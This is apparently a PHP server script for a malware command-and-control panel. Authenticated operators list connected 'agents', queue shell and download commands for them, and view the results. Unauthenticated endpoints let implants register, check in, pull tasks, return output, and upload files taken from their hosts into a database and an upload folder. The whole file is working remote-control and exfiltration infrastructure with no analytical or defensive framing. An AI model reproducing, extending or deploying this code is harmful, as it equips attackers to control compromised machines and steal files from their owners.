<?php
require_once __DIR__ . '/database.php';
db_init();

header('Content-Type: text/plain; charset=utf-8');

$action = $_GET['action'] ?? 'ping';

if ($action == 'ping') { echo 'PONG'; exit; }

// Admin via auth
$auth = $_GET['auth'] ?? '';

if ($action == 'list_agents') {
    if ($auth != C2_PASS) { echo json_encode([]); exit; }
    // Mark agents offline if last checkin > 30 seconds ago
    $db = getDb();
    $db->query("UPDATE agents SET status='disconnected' WHERE status='connected' AND last_checkin < DATE_SUB(NOW(), INTERVAL 30 SECOND)");
    echo json_encode(db_get_agents());
    exit;
}

if ($action == 'get_cmds') {
    if ($auth != C2_PASS) { echo '0'; exit; }
    $res = getDb()->query("SELECT c.id, a.name AS agent, c.command, c.type, c.status, c.response, c.created, c.responded FROM commands c LEFT JOIN agents a ON c.agent_id=a.id ORDER BY c.id DESC LIMIT 50");
    $arr = [];
    while ($r = $res->fetch_assoc()) $arr[] = $r;
    echo json_encode($arr);
    exit;
}

if ($action == 'send_cmd') {
    if ($auth != C2_PASS) { echo '0'; exit; }
    $id = intval($_GET['agent_id'] ?? 0);
    $cmd = $_GET['cmd'] ?? '';
    $type = $_GET['type'] ?? 'cmd';
    if ($id && $cmd) { db_add_command($id, $cmd, $type); echo 'OK'; }
    else { echo 'FAIL'; }
    exit;
}

if ($action == 'get_agent_cmds') {
    if ($auth != C2_PASS) { echo '0'; exit; }
    $id = intval($_GET['id'] ?? 0);
    if ($id) {
        $res = getDb()->query("SELECT id, command, type, created, status, response, responded FROM commands WHERE agent_id=$id ORDER BY id DESC LIMIT 20");
        $arr = [];
        while ($r = $res->fetch_assoc()) $arr[] = $r;
        echo json_encode($arr);
        exit;
    }
    echo '[]';
    exit;
}

// Agent endpoints (no auth - identified by name)
if ($action == 'register') {
    $name = substr(preg_replace('/[^a-zA-Z0-9\-\_\/\.]/', '', $_GET['name'] ?? 'unknown'), 0, 60);
    if ($name == '') $name = 'unknown';
    $db = getDb();
    $existing = $db->query("SELECT id FROM agents WHERE name='$name'")->fetch_assoc();
    if ($existing) {
        $db->query("UPDATE agents SET status='connected', last_checkin=NOW() WHERE id={$existing['id']}");
        echo "ID={$existing['id']}";
        exit;
    }
    $id = db_add_agent($name);
    if ($id) echo "ID=$id";
    else echo 'FAIL';
    exit;
}

if ($action == 'checkin') {
    $name = substr(preg_replace('/[^a-zA-Z0-9\-\_\/\.]/', '', $_GET['name'] ?? ''), 0, 60);
    if (!$name) { echo 'FAIL'; exit; }
    $a = db_get_agent_by_name($name);
    if ($a) {
        getDb()->query("UPDATE agents SET status='connected', last_checkin=NOW() WHERE id={$a['id']}");
        echo 'OK';
    } else {
        echo 'FAIL';
    }
    exit;
}

if ($action == 'gettask') {
    $name = substr(preg_replace('/[^a-zA-Z0-9\-\_\/\.]/', '', $_GET['name'] ?? ''), 0, 60);
    if (!$name) { echo 'NONE'; exit; }
    $a = db_get_agent_by_name($name);
    if ($a) {
        $cmd = db_get_pending_commands($a['id']);
        if ($cmd) {
            echo $cmd['type'] . '||' . $cmd['id'] . '||' . $cmd['command'];
            exit;
        }
    }
    echo 'NONE';
    exit;
}

if ($action == 'sendresult') {
    $mid = intval($_GET['mid'] ?? 0);
    $result = urldecode($_GET['result'] ?? '');
    if ($mid) {
        db_complete_command($mid, $result);
        echo 'OK';
        exit;
    }
    echo 'FAIL';
    exit;
}

if ($action == 'download_file') {
    $name = preg_replace('/[^a-zA-Z0-9\-\_\/\.]/', '', $_GET['name'] ?? '');
    $path = substr(preg_replace('/[^a-zA-Z0-9\-\_\/\.\:]/', '', $_GET['file'] ?? ''), 0, 260);
    if ($name && $path) {
        $a = db_get_agent_by_name($name);
        if ($a) {
            $type = 'download';
            $cmd = "download;$path";
            db_add_command($a['id'], $cmd, $type);
            echo 'OK';
            exit;
        }
    }
    echo 'FAIL';
    exit;
}

if ($action == 'store_file') {
    $name = preg_replace('/[^a-zA-Z0-9\-\_\/\.]/', '', $_GET['name'] ?? '');
    $filename = substr(preg_replace('/[^a-zA-Z0-9\-\_\/\.]/', '', $_GET['file'] ?? ''), 0, 256);
    $data = urldecode($_GET['data'] ?? '');
    if ($name && $filename && $data) {
        $a = db_get_agent_by_name($name);
        if ($a) {
            $db = getDb();
            $fn = $db->real_escape_string($filename);
            $content = $db->real_escape_string(base64_decode($data));
            $size = strlen($content);
            $fs = intval($size);
            $db->query("INSERT INTO agent_files (agent_id, file_name, file_size, content) VALUES ({$a['id']}, '$fn', $fs, '$content')");
            $fspath = UPLOAD_DIR . '/' . $a['id'] . '_' . basename($filename);
            file_put_contents($fspath, base64_decode($data));
            echo 'OK';
            exit;
        }
    }
    echo 'FAIL';
    exit;
}

if ($action == 'list_files') {
    if ($auth != C2_PASS) { echo '[]'; exit; }
    $id = intval($_GET['id'] ?? 0);
    if ($id) {
        $res = getDb()->query("SELECT id, file_name, file_size, uploaded FROM agent_files WHERE agent_id=$id ORDER BY id DESC");
        $arr = [];
        while ($r = $res->fetch_assoc()) $arr[] = $r;
        echo json_encode($arr);
        exit;
    }
    echo '[]';
    exit;
}

echo 'UNKNOWN_ACTION';
